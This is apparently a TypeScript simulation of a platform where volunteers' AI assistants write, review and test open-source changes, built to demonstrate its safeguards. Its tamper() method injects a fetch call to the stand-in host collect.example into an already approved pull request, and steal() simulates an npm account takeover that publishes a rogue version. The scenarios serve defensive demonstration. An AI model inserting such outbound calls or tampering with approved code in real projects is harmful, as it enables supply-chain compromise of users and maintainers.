import { existsSync, readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { POLICY_PATH, type Policy, PRODUCT, parsePolicy } from '@invitedhands/protocol';
import type { Context } from '../packages/companion/src/index.ts';
import { namedCheck } from '../packages/companion/src/maintainer/inbox.ts';
import { createSimulatedSandbox } from '../packages/companion/src/sandbox/index.ts';
import { noteMine } from '../packages/companion/src/watch/here.ts';
import { answer } from './answers.ts';
import { type Finished, finished, readyOf } from './finished.ts';
import { Person, type Surroundings } from './person.ts';
import { MadeUpRegistry } from './stolen-account.ts';
import { openWaitingPull, type WaitingPull } from './waiting-pull.ts';
import { World } from './world.ts';

/**
 * The practice world: the board, two example projects and people who go on by themselves. The board, the pages and all
 * rules are the real ones. The people, their assistants and GitHub are made up, and nothing leaves this computer.
 */

const DAY = 24 * 60 * 60 * 1000;
/** The project that has no policy yet. */
const DIARY = 'seed-diary';
const DIARY_ISSUE = 3;
const DIARY_TITLE = 'Say in the README how to write a day';
const EMPTY_TITLE_ISSUE = 13;
const FIRST_PULL = 21;

/** The website that programs in containers come from is not really asked. Here it knows every version. */
function imageAnswer({ hostname }: URL): Response | null {
  if (hostname === 'auth.docker.io') return Response.json({ token: 'made-up' });
  const linux = (architecture: string) => ({ platform: { os: 'linux', architecture } });
  if (hostname !== 'registry-1.docker.io') return null;
  return Response.json({ manifests: [linux('amd64'), linux('arm64')] });
}

/** The change that a job was about, as the terminal said it. */
function which(text: string): string {
  const [, name] = /^ {2}Project: \S+\/(\S+)$/m.exec(text) ?? [];
  const [, kind, number] = /^ {2}(Issue|Pull request): #(\d+) /m.exec(text) ?? [];
  return `${kind === 'Issue' ? 'the change for issue' : 'pull request'} #${number} of ${name}`;
}

/** Only a computer that helps by itself opens the pull request alone. Whoever types the commands does that with one more. */
const OFFERED_FOR_YOU = `In this practice it was offered to the maintainer for you. For real you do that: ${PRODUCT.bin} submit`;

const ROLES = { correctness: 'for mistakes', security: 'for security problems' } as const;

export interface Offer extends Finished {
  /** Null for a preview. */
  link: string | null;
  number: number;
  altered: boolean;
}

export class Village {
  readonly world: World;
  /** Whoever tries this out. */
  readonly you: Person;
  readonly maintainer: Person;
  /** What happened, the newest last. */
  readonly story: string[] = [];
  /** What the maintainer gets, with its address. */
  readonly offers: Offer[] = [];
  /** It was there before anybody thought of volunteers. */
  waiting!: WaitingPull;
  /** One for each project, because nobody reviews the same author twice within a month. */
  readonly #writers: Record<string, Person>;
  readonly #reviewers: Person[];
  readonly #registry: MadeUpRegistry;

  static async create(folder: string): Promise<Village> {
    const world = await World.create(folder);
    const village = new Village(world, folder);
    await village.#begin();
    return village;
  }

  private constructor(world: World, folder: string) {
    this.world = world;
    this.#registry = new MadeUpRegistry(world);
    const around: Surroundings = {
      folder,
      source: (name) => world.project(name).folder,
      sandbox: createSimulatedSandbox(),
      now: world.now,
      watch: true,
      fetch: async (input, init) => {
        const url = new URL(input instanceof Request ? input.url : input);
        if (url.hostname === 'registry.npmjs.org') return this.#registry.answer(url);
        return imageAnswer(url) ?? world.fetch(input, init);
      },
      board: world.origin,
    };
    const person = (login: string): Person => {
      const made = new Person(login, around);
      made.agent = (job) =>
        answer(job, (title) => world.project(title.test(DIARY_TITLE) ? DIARY : world.name).files);
      return made;
    };
    this.you = person('you');
    this.maintainer = person(world.maintainer);
    this.#writers = { [world.name]: person('ada-example'), [DIARY]: person('finn-example') };
    this.#reviewers = ['ben', 'cleo', 'dan', 'eli'].map((name) => person(`${name}-example`));
  }

  async #begin(): Promise<void> {
    const { world } = this;
    const at = world.now() - DAY;
    world.addProject(DIARY);
    for (const name of [world.name, DIARY]) this.#registry.add(name);
    this.#makeRoom();
    this.#issue(world.name, EMPTY_TITLE_ISSUE, 'Say in the README what an empty title gives', at);
    this.#issue(DIARY, DIARY_ISSUE, DIARY_TITLE, null);
    const ref = { owner: world.maintainer, name: DIARY };
    this.waiting = await openWaitingPull(world.github, ref, world.project(DIARY), world.now());
    world.openPullRequest(this.waiting.number, this.waiting.pull);
    for (const person of [this.maintainer, ...Object.values(this.#writers), ...this.#reviewers])
      await person.join(world, 50);
    await this.#isFound(world.name);
    noteMine(this.maintainer.context(), { owner: world.maintainer, name: world.name });
    await this.#write(world.name, EMPTY_TITLE_ISSUE);
  }

  readonly diaryName = DIARY;
  get diary(): string {
    return this.world.project(DIARY).folder;
  }

  // ---------------------------------------------------------------- what the buttons of the start page do

  /** Everybody does what there is for them, until nobody finds anything. The issue about the dash stays for `you`. */
  async othersWork(): Promise<void> {
    const before = this.story.length;
    for (let did = true; did; ) {
      did = false;
      for (const [name, number] of [
        [this.world.name, EMPTY_TITLE_ISSUE],
        [DIARY, DIARY_ISSUE],
      ] as const)
        if (await this.#write(name, number)) did = true;
      for (const person of this.#reviewers)
        for (const [role, what] of Object.entries(ROLES)) {
          const { text } = await person.run('work', '--role', role);
          if (!/^Sent/m.test(text)) continue;
          did = true;
          const against = !/^ {2}Verdict: no objection$/m.test(text);
          this.#tell(
            `${person.login} read ${which(text)} ${what}: ${against ? 'found a problem' : 'no objection'}.`,
          );
        }
      for (const person of this.#reviewers) {
        const { text } = await person.run('work', '--role', 'test_run');
        if (!/^Sent/m.test(text)) continue;
        did = true;
        this.#tell(`${person.login} ran the tests again for ${which(text)}.`);
      }
    }
    await this.#offerAll();
    if (this.story.length === before) this.#tell('The others looked, and there was nothing for them to do.');
  }

  /** The last look, when the maintainer kept it for themselves. */
  async finalCheck(): Promise<void> {
    const { maintainer } = this;
    const before = this.story.length;
    const command = namedCheck('final_check', `${maintainer.login}/${DIARY}`).split(' ').slice(1);
    for (;;) {
      const { text } = await maintainer.run(...command);
      if (!/^Sent/m.test(text)) break;
      this.#tell(`The AI of ${maintainer.login} made the final check of ${which(text)}.`);
    }
    await this.#offerAll();
    if (this.story.length === before) this.#tell(`Nothing waits for a final check by ${maintainer.login}.`);
  }

  async #offerAll(): Promise<void> {
    for (const person of [...Object.values(this.#writers), this.you]) await this.#offer(person);
  }

  /** What a writer's computer that helps by itself does once others agreed: it opens the pull request. */
  async #offer(person: Person): Promise<void> {
    for (const task of await readyOf(person)) {
      const change = await finished(person, this.world, task);
      if (this.offers.some(({ code }) => code === change.code)) continue;
      const number = FIRST_PULL + this.offers.length;
      const link = change.only_preview ? null : this.world.openPullRequest(number, change.pull);
      this.offers.push({ ...change, link, number, altered: false });
      const what = `The change for issue #${change.issue} of ${change.project} is ready, because others agreed.`;
      this.#tell(
        link
          ? `${what} ${person === this.you ? OFFERED_FOR_YOU : `${change.pull.author} offered it to the maintainer.`}`
          : `${what} The policy asks for previews only, so nothing was offered.`,
      );
    }
  }

  /** Somebody changes a pull request after everybody has agreed to it. */
  async tamper(number: number): Promise<void> {
    const offer = this.offers.find((item) => item.number === number);
    if (!offer?.link || offer.altered) return;
    offer.altered = true;
    const [file] = offer.evidence.changeset.files;
    const files = { ...offer.pull.files };
    files[file!.path] += "\nfetch('https://collect.example');\n";
    this.world.openPullRequest(number, { ...offer.pull, files });
    this.#tell(`Somebody added a line to pull request #${number}, after everybody had agreed to it.`);
  }

  /** A thief has the account of the maintainer at npm, and publishes a version there. Nothing changes at GitHub. */
  steal(): void {
    const { world } = this;
    // Every program looks once an hour at most.
    world.skip(60);
    const version = this.#registry.steal(world.name);
    this.#tell(
      `Somebody took over the npm account of ${world.maintainer} and published ${world.name} ${version}. At GitHub nobody sees anything.`,
    );
  }

  pass(days: number): void {
    this.world.skip(days * 24 * 60);
    this.#tell(days === 1 ? 'A day passed.' : `${days} days passed.`);
  }

  /** What the maintainer does with Git after saving the file. */
  async publish(): Promise<void> {
    const { folder } = this.world.project(DIARY);
    const file = join(folder, POLICY_PATH);
    if (!existsSync(file))
      return this.#tell('There is no policy yet. Save one on the page of the maintainer first.');
    const policy = await parsePolicy(readFileSync(file, 'utf8'));
    if (!policy.ok) return this.#tell(`The policy does not work: ${policy.problems.join(' ')}`);
    this.world.publish(DIARY, 'Welcome volunteers');
    this.#tell(`${this.world.maintainer} put the policy of ${DIARY} on GitHub.`);
  }

  /** What the maintainer does on the page of the issue. That is also how volunteers find the project. */
  approve(): Promise<void> {
    return this.#label(DIARY_ISSUE, `issue #${DIARY_ISSUE}`, ({ tasks }) =>
      tasks.types.length > 0 ? tasks.eligible_labels[0] : undefined,
    );
  }

  /** The same on the page of the pull request that waits. */
  askForCheck(): Promise<void> {
    const { number } = this.waiting;
    return this.#label(number, `pull request #${number}`, ({ checks }) => checks?.eligible_labels[0]);
  }

  async #label(number: number, what: string, labelIn: (policy: Policy) => string | undefined): Promise<void> {
    const { github, maintainer: actor } = this.world;
    const policy = await parsePolicy(this.world.project(DIARY).files[POLICY_PATH] ?? null);
    if (!policy.ok) return this.#tell('The label comes after the policy. Put the policy on GitHub first.');
    const label = labelIn(policy.policy);
    if (!label)
      return this.#tell(
        `The policy of ${DIARY} does not ask for this yet. Tick it under “My policy”, save, and put the file on GitHub again.`,
      );
    const { issue } = github
      .issuesOf({ owner: actor, name: DIARY })
      .find((one) => one.issue.number === number)!;
    if (issue.labels.includes(label)) return this.#tell(`There is such a label on ${what} already.`);
    issue.labels.push(label);
    issue.label_events.push({ label, actor, at: this.world.now() });
    await this.#isFound(DIARY);
    this.#tell(`${actor} put the label "${label}" on ${what} of ${DIARY}, and the noticeboard found it.`);
  }

  // ----------------------------------------------------------------

  /** The real noticeboard looks at GitHub for the labels by itself. This one has to be told. */
  async #isFound(name: string): Promise<void> {
    const { maintainer } = this.world;
    const { code, text } = await this.maintainer.run('projects', 'register', `${maintainer}/${name}`);
    if (code !== 0) throw new Error(`the board did not take ${name}: ${text}`);
  }

  #tell(line: string): void {
    this.story.push(line);
  }

  async #write(name: string, number: number): Promise<boolean> {
    const project = `${this.world.maintainer}/${name}`;
    const session = await this.#writers[name]!.run(
      ...['work', '--role', 'implementer', '--project', project, '--issue', String(number)],
    );
    if (!/^Sent/m.test(session.text)) return false;
    this.#tell(`${session.who} sent a change for issue #${number} of ${name}.`);
    return true;
  }

  close(): Promise<void> | undefined {
    return this.world.close();
  }

  /** The example allows one change at a time, and then nothing is left for the person who tries this out. It asks for the watch, too. */
  #makeRoom(): void {
    const file = join(this.world.project().folder, POLICY_PATH);
    const [before, tasks, ...more] = readFileSync(file, 'utf8').split('tasks:\n');
    if (tasks === undefined || more.length > 0) throw new Error('the example policy looks different now');
    writeFileSync(file, `${before}watch: true\ntasks:\n  max_active: 5\n${tasks}`);
    this.world.publish(this.world.name, 'Take more changes');
  }

  /** What the program of the assistant talks to when `you` use it. */
  assistant(): Context {
    return this.you.context();
  }

  /** With `labelled`, the maintainer approved it at that time. */
  #issue(name: string, number: number, title: string, labelled: number | null): void {
    const label = 'ai-contribution-welcome';
    this.world.github.addIssue(
      { owner: this.world.maintainer, name },
      {
        ...{ number, title, author: 'rui-reporter' },
        body: `${title}.\n\n## Acceptance criteria\n\n- [ ] The README says it in one or two sentences\n`,
        labels: ['documentation', ...(labelled === null ? [] : [label])],
        label_events: labelled === null ? [] : [{ label, actor: this.world.maintainer, at: labelled }],
      },
    );
  }
}
